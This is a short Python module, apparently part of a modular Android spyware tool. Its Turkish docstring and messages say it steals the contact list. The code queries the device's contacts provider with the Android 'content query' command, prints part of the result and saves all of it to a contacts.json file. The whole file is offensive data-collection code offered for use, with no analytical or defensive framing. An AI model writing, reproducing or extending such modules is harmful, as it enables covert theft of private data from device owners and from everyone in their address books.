#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
REHBER MODÜLÜ - Kişileri çal
"""

import subprocess
import json
from core.base import BaseModule

class ContactsModule(BaseModule):
    def run(self):
        print("[+] Rehber çalınıyor...")
        
        try:
            # Android content provider ile rehber oku
            result = subprocess.run(
                ['content', 'query', '--uri', 'content://contacts/people'],
                capture_output=True,
                text=True
            )
            
            if result.stdout:
                print("[+] Rehber verileri:")
                print(result.stdout[:500])
                
                self.save_result(
                    {'contacts': result.stdout},
                    'contacts.json'
                )
            else:
                print("[!] Rehber okunamadı!")
                
        except Exception as e:
            print(f"[!] Hata: {e}")
    
    def stop(self):
        pass
